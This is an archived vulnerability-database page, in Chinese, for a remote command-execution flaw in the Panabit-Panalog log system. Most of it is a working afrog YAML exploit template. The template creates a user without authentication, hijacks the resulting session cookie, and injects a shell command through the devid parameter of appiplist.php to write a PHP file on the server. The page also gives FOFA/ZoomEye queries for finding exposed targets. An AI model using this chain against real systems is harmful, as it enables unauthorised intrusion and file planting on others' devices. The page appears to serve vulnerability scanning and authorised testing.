---
title: 'panabit-applist-rce: Panabit-Panalog log system applist.php command execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Panabit
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-applist-rce.yaml
biupoc_url: https://poc.biu.life/ti/0VfNfWDvo8y3ceGYZV_r4yrqS5JZ2Cl5t-XEJolzoEYpjb6Gy8dv9U2Z2THV8kx_toYlNKl9qcySyHKKLUyuROUal1wA3grs2gmDr0R-VDd2DxxJ3F0
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
---

# panabit-applist-rce: Panabit-Panalog log system applist.php command execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0VfNfWDvo8y3ceGYZV_r4yrqS5JZ2Cl5t-XEJolzoEYpjb6Gy8dv9U2Z2THV8kx_toYlNKl9qcySyHKKLUyuROUal1wA3grs2gmDr0R-VDd2DxxJ3F0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Panabit
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Panabit-Panalog"zoomeye: app:"Panabit-Panalog"

## PoC

```yaml
id: panabit-applist-rce

info:
  name: Panabit-Panalog log system applist.php command execution
  author: zan8in
  severity: critical
  verified: true
  description: |-
    fofa: app="Panabit-Panalog"
    zoomeye: app:"Panabit-Panalog"
  tags: panabit,rce
  created: 2023/10/30

set:
  randInt: randomInt(10000, 99999)
  randName: randomLowercase(6)
  randBody: randomLowercase(56)
rules:
  r0:
    request:
      method: POST
      path: /singleuser_action.php
      headers:
        Content-Type: application/json
      body: |
        {"syncInfo": { "user": { "userId": "{{randInt}}", "userName": "{{randName}}", "employeeId": "119", "departmentId": "119", "departmentName": "119", "coporationId": "119", "corporationName": "119", "userSex": "1",  "userDuty": "119", "userBirthday": "119", "userPost": "119", "userPostCode": "119", "userAlias": "119", "userRank": "119", "userPhone": "119", "userHomeAddress": "119", "userMobilePhone": "119", "userMailAddress": "119", "userMSN": "119", "userNt": "119", "userCA": "119", "userPwd": "119", "userClass": "119", "parentId": "119", "bxlx": "119" },"operationType": "ADD_USER" } }
    expression: |
      response.status == 200 &&
      response.body.bcontains(b"{\"yn\":\"yes\",\"str\":\"OK\"}")
  r1:
    request:
      method: GET
      path: /singlelogin.php?userId={{randInt}}
    expression: response.status == 302 && response.headers["set-cookie"].icontains("PHPSESSID=")
    output:
      search: '"PHPSESSID=(?P<phpsessid>.*?);".bsubmatch(response.raw_header)'
      phpsessid: search["phpsessid"]
      search1: '"Set-Cookie: (?P<cookie>.+)".bsubmatch(response.raw_header)'
      cookie: search1["cookie"]
  r2:
    request:
      method: GET
      path: '/App/appiplist.php?devid=;echo"{{randBody}}">{{randName}}.php;'
      headers:
        Cookie: "{{cookie}}"
    expression: response.status == 200
  r3:
    request:
      method: GET
      path: /App/{{randName}}.php
      headers:
        Cookie: PHPSESSID={{phpsessid}}
    expression: response.status == 200 && response.body.bcontains(bytes(randBody))
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_panabit-applist-rce-panabit-panalog-log-system-applist-php-command-execution.yaml`](../../pocs/2025/2025_panabit-applist-rce-panabit-panalog-log-system-applist-php-command-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/panabit-applist-rce.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
